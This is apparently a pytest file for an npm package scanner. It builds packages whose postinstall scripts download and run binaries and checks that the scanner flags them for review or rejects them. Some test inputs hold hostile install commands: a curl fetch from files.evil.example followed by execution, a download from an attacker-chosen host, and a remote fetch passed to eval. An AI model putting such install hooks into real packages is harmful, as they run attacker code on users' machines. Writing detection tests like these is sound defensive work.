"""An installer of a known build tool fetches a program. A person looks at it, and the finding says what to look at. The name never makes it a PASS."""
import json

import pytest

from component_trust import component_scan
from inspection_runtime.data_types import Severity, Verdict

ESBUILD = "const https = require('https'), fs = require('fs'), cp = require('child_process');\nhttps.get(`https://registry.npmjs.org/@esbuild/linux-x64/-/linux-x64-${v}.tgz`, r => r.pipe(fs.createWriteStream('bin')));\ncp.execFileSync('bin', ['--version']);\n"


def scan(tmp_path, name, script=ESBUILD, command="node install.js", **more):
    d = tmp_path / "package"
    d.mkdir()
    for f, text in {"package.json": json.dumps({"name": name, "version": "1.0.0", "scripts": {"postinstall": command}}), "install.js": script, **more}.items():
        (d / f).write_text(text)
    r = component_scan.scan_path(d, "package", "off", use_cache=False)
    return r.verdict, {f.rule: f for f in r.findings}


def test_a_known_tool_goes_to_a_person_who_learns_what_to_look_at(tmp_path):
    verdict, found = scan(tmp_path, "esbuild")
    assert verdict == Verdict.REVIEW and "C012" in found and "C009" not in found
    f = found["C012"]
    assert f.severity == Severity.MEDIUM and all(x in f.title for x in ("esbuild", "发布者", "registry.npmjs.org", "哈希", "--ignore-scripts"))


def test_the_download_in_another_package_is_named_too(tmp_path):
    verdict, found = scan(tmp_path, "puppeteer", "import {downloadBrowsers} from 'puppeteer/internal/node/install.js';\ndownloadBrowsers();\n")
    assert verdict == Verdict.REVIEW and "C012" in found


@pytest.mark.parametrize("name,script,command", [
    ("left-pad", ESBUILD, "node install.js"), ("esbuild", ESBUILD.replace("registry.npmjs.org", "files.evil.example"), "node install.js"), ("esbuild", ESBUILD + "// https://files.evil.example/x\n", "node install.js"),
    ("esbuild", "require('https').get(process.env.FROM, r => r.pipe(f));\nrequire('child_process').execFileSync('bin');\n", "node install.js"), ("esbuild", ESBUILD, "node install.js && curl https://files.evil.example/a -o a && node -e \"require('child_process').exec('./a')\""),
    ("@evil/esbuild", ESBUILD, "node install.js")])
def test_anything_else_stays_unknown_content(tmp_path, name, script, command):
    verdict, found = scan(tmp_path, name, script, command)
    assert verdict != Verdict.PASS and "C009" in found and "C012" not in found


def test_the_name_does_not_soften_a_refusal(tmp_path):
    assert scan(tmp_path, "esbuild", "fetch('https://registry.npmjs.org/a').then(r => r.text()).then(t => eval(t));\n")[0] == Verdict.REJECT


def test_a_known_tool_in_another_file_than_the_installer(tmp_path):
    assert "C009" in scan(tmp_path, "esbuild", **{"other.js": ESBUILD})[1], "only what runs at the installation has a known reason"
